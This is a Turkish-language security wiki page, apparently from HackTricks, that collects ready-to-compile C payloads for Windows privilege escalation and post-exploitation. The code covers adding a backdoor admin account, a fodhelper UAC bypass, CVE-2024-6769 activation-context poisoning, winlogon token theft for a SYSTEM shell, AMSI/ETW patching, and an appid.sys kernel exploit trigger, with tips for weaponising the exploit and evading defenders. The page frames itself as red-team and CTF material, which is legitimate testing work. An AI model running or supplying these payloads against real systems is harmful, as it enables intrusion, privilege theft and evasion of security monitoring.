# <span class="translation-source-anchor" id="windows-c-payloads"></span>Windows C Yükleri

{{#include ../../banners/hacktricks-training.md}}

Bu sayfada Windows Yerel Ayrıcalık Yükseltme veya istismar sonrası işlemler sırasında işe yarayan **küçük, bağımsız C kod parçacıkları** derlenmiştir.  Her yük **kopyalayıp yapıştırmaya uygun** olacak şekilde tasarlanmıştır, yalnızca Windows API'sini / C çalışma zamanını gerektirir ve `i686-w64-mingw32-gcc` (x86) veya `x86_64-w64-mingw32-gcc` (x64) ile derlenebilir.

> ⚠️  Bu yükler, işlemin eylemi gerçekleştirmek için gereken en düşük ayrıcalıklara zaten sahip olduğunu varsayar (ör. `SeDebugPrivilege`, `SeImpersonatePrivilege` veya UAC atlatma için orta bütünlük bağlamı).  Bir güvenlik açığının istismar edilerek rastgele yerel kod yürütme olanağı sağladığı **kırmızı takım veya CTF ortamları** için tasarlanmışlardır.

---

## <span class="translation-source-anchor" id="add-local-administrator-user"></span>Yerel yönetici kullanıcısı ekle

```c
// i686-w64-mingw32-gcc -s -O2 -o addadmin.exe addadmin.c
#include <stdlib.h>
int main(void) {
    system("net user hacker Hacker123! /add");
    system("net localgroup administrators hacker /add");
    return 0;
}
```

---

## <span class="translation-source-anchor" id="uac-bypass--fodhelperexe-registry-hijack-medium--high-integrity"></span>UAC Atlatma – `fodhelper.exe` Kayıt Defteri Ele Geçirme (Orta → Yüksek bütünlük)
Güvenilen **`fodhelper.exe`** ikilisi çalıştırıldığında, aşağıdaki kayıt defteri yolunu **`DelegateExecute` fiilini filtrelemeden** sorgular.  Bu anahtarın altına komutumuzu yerleştirerek saldırgan, diske dosya bırak*madan* UAC'yi atlatabilir.<sup>[[1]](#references)</sup>

*`fodhelper.exe` tarafından sorgulanan kayıt defteri yolu*
```
HKCU\Software\Classes\ms-settings\Shell\Open\command
```
Yükseltilmiş bir `cmd.exe` açan basit bir kavram kanıtı:

```c
// x86_64-w64-mingw32-gcc -municode -s -O2 -o uac_fodhelper.exe uac_fodhelper.c
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <stdlib.h>
#include <stdio.h>
#include <string.h>

int main(void) {
    HKEY hKey;
    const char *payload = "C:\\Windows\\System32\\cmd.exe"; // change to arbitrary command

    // 1. Create the vulnerable registry key
    if (RegCreateKeyExA(HKEY_CURRENT_USER,
        "Software\\Classes\\ms-settings\\Shell\\Open\\command", 0, NULL, 0,
        KEY_WRITE, NULL, &hKey, NULL) == ERROR_SUCCESS) {

        // 2. Set default value => our payload
        RegSetValueExA(hKey, NULL, 0, REG_SZ,
            (const BYTE*)payload, (DWORD)strlen(payload) + 1);

        // 3. Empty "DelegateExecute" value = trigger (")
        RegSetValueExA(hKey, "DelegateExecute", 0, REG_SZ,
            (const BYTE*)"", 1);

        RegCloseKey(hKey);

        // 4. Launch auto-elevated binary
        system("fodhelper.exe");
    }
    return 0;
}
```
*Windows 10 22H2 ve Windows 11 23H2'de (Temmuz 2025 yamalarıyla) test edilmiştir. Microsoft, `DelegateExecute` yolundaki eksik bütünlük denetimini düzeltmediği için atlatma hâlâ çalışmaktadır.*

---

## <span class="translation-source-anchor" id="uac-bypass--activation-context-cache-poisoning-ctfmonexe-cve-2024-6769"></span>UAC Atlatma – Etkinleştirme Bağlamı Önbelleği Zehirleme (`ctfmon.exe`, CVE-2024-6769)
Sürücü eşlemesini değiştirme + etkinleştirme bağlamı önbelleğini zehirleme, yamalı Windows 10/11 derlemelerinde bile çalışmaya devam ediyor; çünkü `ctfmon.exe`, arayanın taklit edilmiş `C:` sürücüsünden sorunsuzca yükleme yapan ve `CSRSS`'in önbelleğe aldığı DLL yönlendirmelerini yeniden kullanan, yüksek bütünlüklü ve güvenilir bir kullanıcı arabirimi işlemi olarak çalışır. İstismar şöyle gerçekleşir: `C:` sürücüsünü saldırganın kontrolündeki depolama alanına yönlendirin, truva atı eklenmiş `msctf.dll` dosyasını bırakın, yüksek bütünlük düzeyi elde etmek için `ctfmon.exe`'yi başlatın, ardından otomatik yükseltilen bir ikili dosyanın kullandığı bir DLL'yi yönlendiren bir manifesti önbelleğe alması için `CSRSS`'den istekte bulunun (ör. `fodhelper.exe`) böylece sonraki başlatma, yükünüzü UAC istemi olmadan devralır.<sup>[[5]](#references)</sup>

Uygulanabilir iş akışı:
1. Sahte bir `%SystemRoot%\System32` dizin ağacı hazırlayın ve ele geçirmeyi planladığınız yasal ikiliyi (genellikle `ctfmon.exe`) kopyalayın.
2. İşleminizde `C:` eşlemesini değiştirmek için `DefineDosDevice(DDD_RAW_TARGET_PATH)` kullanın; değişikliğin yerel kalması için `DDD_NO_BROADCAST_SYSTEM` seçeneğini koruyun.
3. DLL'nizi ve manifestinizi sahte dizin ağacına bırakın, manifesti etkinleştirme bağlamı önbelleğine eklemek için `CreateActCtx/ActivateActCtx` çağrısı yapın, ardından yönlendirilen DLL'nin doğrudan kabuk kodunuza çözülmesi için otomatik yükseltilen ikiliyi başlatın.
4. Saldırgan izlerini silmek için işiniz bittiğinde önbellek girdisini (`sxstrace ClearCache`) silin veya sistemi yeniden başlatın.

<details>
<summary>C - Sahte sürücü + manifest zehirleme yardımcı aracı (CVE-2024-6769)</summary>

```c
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <shlwapi.h>
#pragma comment(lib, "shlwapi.lib")

BOOL WriteWideFile(const wchar_t *path, const wchar_t *data) {
    HANDLE h = CreateFileW(path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return FALSE;
    DWORD bytes = (DWORD)(wcslen(data) * sizeof(wchar_t));
    BOOL ok = WriteFile(h, data, bytes, &bytes, NULL);
    CloseHandle(h);
    return ok;
}

int wmain(void) {
    const wchar_t *stage = L"C:\\Users\\Public\\fakeC\\Windows\\System32";
    SHCreateDirectoryExW(NULL, stage, NULL);
    CopyFileW(L"C:\\Windows\\System32\\ctfmon.exe", L"C:\\Users\\Public\\fakeC\\Windows\\System32\\ctfmon.exe", FALSE);
    CopyFileW(L".\\msctf.dll", L"C:\\Users\\Public\\fakeC\\Windows\\System32\\msctf.dll", FALSE);

    DefineDosDeviceW(DDD_RAW_TARGET_PATH | DDD_NO_BROADCAST_SYSTEM,
                     L"C:", L"\\??\\C:\\Users\\Public\\fakeC");

    const wchar_t manifest[] =
        L"<?xml version='1.0' encoding='UTF-8' standalone='yes'?>"
        L"<assembly xmlns='urn:schemas-microsoft-com:asm.v1' manifestVersion='1.0'>"
        L" <dependency><dependentAssembly>"
        L"  <assemblyIdentity name='Microsoft.Windows.Common-Controls' version='6.0.0.0'"
        L"   processorArchitecture='amd64' publicKeyToken='6595b64144ccf1df' language='*' />"
        L"  <file name='advapi32.dll' loadFrom='C:\\Users\\Public\\fakeC\\Windows\\System32\\msctf.dll' />"
        L" </dependentAssembly></dependency></assembly>";
    WriteWideFile(L"C:\\Users\\Public\\fakeC\\payload.manifest", manifest);

    ACTCTXW act = { sizeof(act) };
    act.lpSource = L"C:\\Users\\Public\\fakeC\\payload.manifest";
    ULONG_PTR cookie = 0;
    HANDLE ctx = CreateActCtxW(&act);
    ActivateActCtx(ctx, &cookie);

    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi = { 0 };
    CreateProcessW(L"C:\\Windows\\System32\\ctfmon.exe", NULL, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);

    WaitForSingleObject(pi.hProcess, 2000);
    DefineDosDeviceW(DDD_REMOVE_DEFINITION, L"C:", L"\\??\\C:\\Users\\Public\\fakeC");
    return 0;
}
```

</details>

Temizleme ipucu: SYSTEM yetkisiyle kabuk açtıktan sonra test sırasında `sxstrace Trace -logfile %TEMP%\sxstrace.etl` komutunu, ardından `sxstrace Parse` komutunu çalıştırın; günlükte manifestinizin adını görüyorsanız savunmacılar da görebilir, bu nedenle her çalıştırmada yolları değiştirin.

---

## <span class="translation-source-anchor" id="spawn-system-shell-via-token-duplication-sedebugprivilege--seimpersonateprivilege"></span>Token çoğaltma yoluyla SYSTEM kabuğu başlatma (`SeDebugPrivilege` + `SeImpersonatePrivilege`)
Geçerli işlem `SeDebug` ve `SeImpersonate` ayrıcalıklarının **her ikisine de** sahipse (birçok hizmet hesabında yaygındır), `winlogon.exe` işleminden belirteci çalabilir, çoğaltabilir ve yükseltilmiş bir işlem başlatabilirsiniz:

```c
// x86_64-w64-mingw32-gcc -O2 -o system_shell.exe system_shell.c -ladvapi32 -luser32
#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>

DWORD FindPid(const wchar_t *name) {
    PROCESSENTRY32W pe = { .dwSize = sizeof(pe) };
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    if (!Process32FirstW(snap, &pe)) return 0;
    do {
        if (!_wcsicmp(pe.szExeFile, name)) {
            DWORD pid = pe.th32ProcessID;
            CloseHandle(snap);
            return pid;
        }
    } while (Process32NextW(snap, &pe));
    CloseHandle(snap);
    return 0;
}

int wmain(void) {
    DWORD pid = FindPid(L"winlogon.exe");
    if (!pid) return 1;

    HANDLE hProc   = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    HANDLE hToken  = NULL, dupToken = NULL;

    if (OpenProcessToken(hProc, TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY | TOKEN_QUERY, &hToken) &&
        DuplicateTokenEx(hToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &dupToken)) {

        STARTUPINFOW si = { .cb = sizeof(si) };
        PROCESS_INFORMATION pi = { 0 };
        if (CreateProcessWithTokenW(dupToken, LOGON_WITH_PROFILE,
                L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL, CREATE_NEW_CONSOLE,
                NULL, NULL, &si, &pi)) {
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
        }
    }
    if (hProc) CloseHandle(hProc);
    if (hToken) CloseHandle(hToken);
    if (dupToken) CloseHandle(dupToken);
    return 0;
}
```
Bunun nasıl çalıştığına dair daha ayrıntılı açıklama için şuraya bakın:

{{#ref}}
sedebug-+-seimpersonate-copy-token.md
{{#endref}}

---

## <span class="translation-source-anchor" id="in-memory-amsi--etw-patch-defence-evasion"></span>Bellek İçi AMSI ve ETW Yaması (Savunmadan Kaçınma)
Modern AV/EDR motorlarının çoğu, kötü amaçlı davranışları incelemek için **AMSI** ve **ETW** 'ye güvenir. Geçerli işlemin içinde her iki arayüze de erken yama uygulamak, betik tabanlı yüklerin (ör. PowerShell, JScript) taranmasını önler.<sup>[[2]](#references)</sup>

```c
// gcc -o patch_amsi.exe patch_amsi.c -lntdll
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <stdio.h>

void Patch(BYTE *address) {
    DWORD oldProt;
    // mov eax, 0x80070057 ; ret  (AMSI_RESULT_E_INVALIDARG)
    BYTE patch[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
    VirtualProtect(address, sizeof(patch), PAGE_EXECUTE_READWRITE, &oldProt);
    memcpy(address, patch, sizeof(patch));
    VirtualProtect(address, sizeof(patch), oldProt, &oldProt);
}

int main(void) {
    HMODULE amsi  = LoadLibraryA("amsi.dll");
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");

    if (amsi)  Patch((BYTE*)GetProcAddress(amsi,  "AmsiScanBuffer"));
    if (ntdll) Patch((BYTE*)GetProcAddress(ntdll, "EtwEventWrite"));

    MessageBoxA(NULL, "AMSI & ETW patched!", "OK", MB_OK);
    return 0;
}
```
*Yukarıdaki yama yalnızca bu işlem için geçerlidir; yamayı uyguladıktan sonra yeni bir PowerShell başlatırsanız AMSI/ETW denetimi olmadan çalışır.*

---

## <span class="translation-source-anchor" id="create-child-as-protected-process-light-ppl"></span>Alt işlemi Protected Process Light (PPL) olarak oluşturma
`STARTUPINFOEX` + `PROC_THREAD_ATTRIBUTE_PROTECTION_LEVEL` kullanarak, oluşturma sırasında bir alt işlem için PPL koruma düzeyi isteyin. Bu, belgelenmiş bir API'dir ve yalnızca hedef görüntü istenen imzalayan sınıfı (Windows/WindowsLight/Antimalware/LSA/WinTcb) için imzalanmışsa başarılı olur.<sup>[[3]](#references)[[4]](#references)</sup>

```c
// x86_64-w64-mingw32-gcc -O2 -o spawn_ppl.exe spawn_ppl.c
#include <windows.h>

int wmain(void) {
    STARTUPINFOEXW si = {0};
    PROCESS_INFORMATION pi = {0};
    si.StartupInfo.cb = sizeof(si);

    SIZE_T attrSize = 0;
    InitializeProcThreadAttributeList(NULL, 1, 0, &attrSize);
    si.lpAttributeList = (PPROC_THREAD_ATTRIBUTE_LIST)HeapAlloc(GetProcessHeap(), 0, attrSize);
    InitializeProcThreadAttributeList(si.lpAttributeList, 1, 0, &attrSize);

    DWORD lvl = PROTECTION_LEVEL_ANTIMALWARE_LIGHT; // choose the desired level
    UpdateProcThreadAttribute(si.lpAttributeList, 0,
        PROC_THREAD_ATTRIBUTE_PROTECTION_LEVEL,
        &lvl, sizeof(lvl), NULL, NULL);

    if (!CreateProcessW(L"C\\\Windows\\\System32\\\notepad.exe", NULL, NULL, NULL, FALSE,
                        EXTENDED_STARTUPINFO_PRESENT, NULL, NULL, &si.StartupInfo, &pi)) {
        // likely ERROR_INVALID_IMAGE_HASH (577) if the image is not properly signed for that level
        return 1;
    }
    DeleteProcThreadAttributeList(si.lpAttributeList);
    HeapFree(GetProcessHeap(), 0, si.lpAttributeList);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return 0;
}
```

En sık kullanılan düzeyler:
- `PROTECTION_LEVEL_WINDOWS_LIGHT` (2)
- `PROTECTION_LEVEL_ANTIMALWARE_LIGHT` (3)
- `PROTECTION_LEVEL_LSA_LIGHT` (4)

Protection (Koruma) sütununu denetleyerek sonucu Process Explorer/Process Hacker ile doğrulayın.

---

## <span class="translation-source-anchor" id="local-service---kernel-via-appidsys-smart-hash-ioctl-0x22a018-cve-2024-21338"></span>Yerel Hizmet -> `appid.sys` Smart-Hash üzerinden Çekirdek (`IOCTL 0x22A018`, CVE-2024-21338)
`appid.sys`, arayan `LOCAL SERVICE` olarak çalıştığı sürece kullanıcı tarafından sağlanan işlev işaretçilerini kabul eden bir smart-hash bakım IOCTL'si sunan bir aygıt nesnesi (`\\.\\AppID`) sağlar; Lazarus bunu PPL'yi devre dışı bırakmak ve rastgele sürücüler yüklemek için kötüye kullanıyor, bu nedenle kırmızı ekiplerin laboratuvar kullanımı için hazır bir tetikleyicisi olmalı.<sup>[[6]](#references)</sup>

İşleyişe ilişkin notlar:
- Yine de bir `LOCAL SERVICE` belirtecine ihtiyacınız var. `SeImpersonatePrivilege` kullanarak bu belirteci `Schedule` veya `WdiServiceHost` üzerinden çalın, ardından ACL denetimlerinin geçmesi için aygıta erişmeden önce kimliğine bürünün.
- `0x22A018` IOCTL'si, iki geri çağırma işaretçisi (uzunluk sorgusu + okuma işlevi) içeren bir yapı bekler. Her ikisini de belirteç üzerine yazma işlemi hazırlayan veya ring-0 ilkellerini eşleyen kullanıcı modu taslaklarına yönlendirin; ancak zincir sırasında KernelPatchGuard'ın çökmesini önlemek için arabellekleri RWX tutun.
- Başarılı olduktan sonra kimliğe bürünmeyi bırakın ve aygıt tanıtıcısını geri alın; savunma ekipleri artık beklenmeyen `Device\\AppID` tanıtıcılarını arıyor, bu nedenle ayrıcalık kazanır kazanmaz tanıtıcıyı kapatın.

<details>
<summary>C - `appid.sys` smart-hash kötüye kullanımı için iskelet tetikleyici</summary>

```c
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <stdio.h>

typedef struct _APPID_SMART_HASH {
    ULONGLONG UnknownCtx[4];
    PVOID QuerySize;   // called first
    PVOID ReadBuffer;  // called with size returned above
    BYTE  Reserved[0x40];
} APPID_SMART_HASH;

DWORD WINAPI KernelThunk(PVOID ctx) {
    // map SYSTEM shellcode, steal token, etc.
    return 0;
}

int wmain(void) {
    HANDLE hDev = CreateFileW(L"\\\\.\\AppID", GENERIC_WRITE, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (hDev == INVALID_HANDLE_VALUE) {
        printf("[-] CreateFileW failed: %lu\n", GetLastError());
        return 1;
    }

    APPID_SMART_HASH in = {0};
    in.QuerySize = KernelThunk;
    in.ReadBuffer = KernelThunk;

    DWORD bytes = 0;
    if (!DeviceIoControl(hDev, 0x22A018, &in, sizeof(in), NULL, 0, &bytes, NULL)) {
        printf("[-] DeviceIoControl failed: %lu\n", GetLastError());
    }
    CloseHandle(hDev);
    return 0;
}
```

</details>

Silahlandırılmış bir derleme için gereken asgari düzeltme: `VirtualAlloc` ile RWX bir bölüm eşleyin, belirteç çoğaltma taslağınızı buraya kopyalayın, `KernelThunk = section` olarak ayarlayın ve `DeviceIoControl` döndüğünde PPL altında bile SYSTEM yetkisine sahip olmalısınız.

---

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [İlk yazı: Hoş geldiniz ve dosyasız UAC atlatma (fodhelper.exe / ms-settings DelegateExecute)](https://winscripting.blog/2017/05/12/first-entry-welcome-and-uac-bypass/)
- [2] [Bellek Yamasıyla AMSI Atlatma](https://rastamouse.me/memory-patching-amsi-bypass/)
- [3] [CreateProcessAsPPL – asgari PPL işlem başlatıcısı](https://github.com/2x7EQ13/CreateProcessAsPPL)
- [4] [UpdateProcThreadAttribute işlevi (Win32 uygulamaları) - Microsoft Learn](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-updateprocthreadattribute)
- [5] [Yeni Exploit Zinciri Windows UAC Atlatmasını Sağlıyor](https://www.darkreading.com/vulnerabilities-threats/exploit-chain-windows-uac-bypass)
- [6] [Lazarus ve FudModule Rootkit’i: Yönetici-Kernel Sıfırıncı Gün Açığıyla BYOVD’nin Ötesinde](https://www.gendigital.com/blog/insights/research/lazarus-and-the-fudmodule-rootkit-beyond-byovd-with-an-admin-to-kernel-zero-day)

{{#include ../../banners/hacktricks-training.md}}
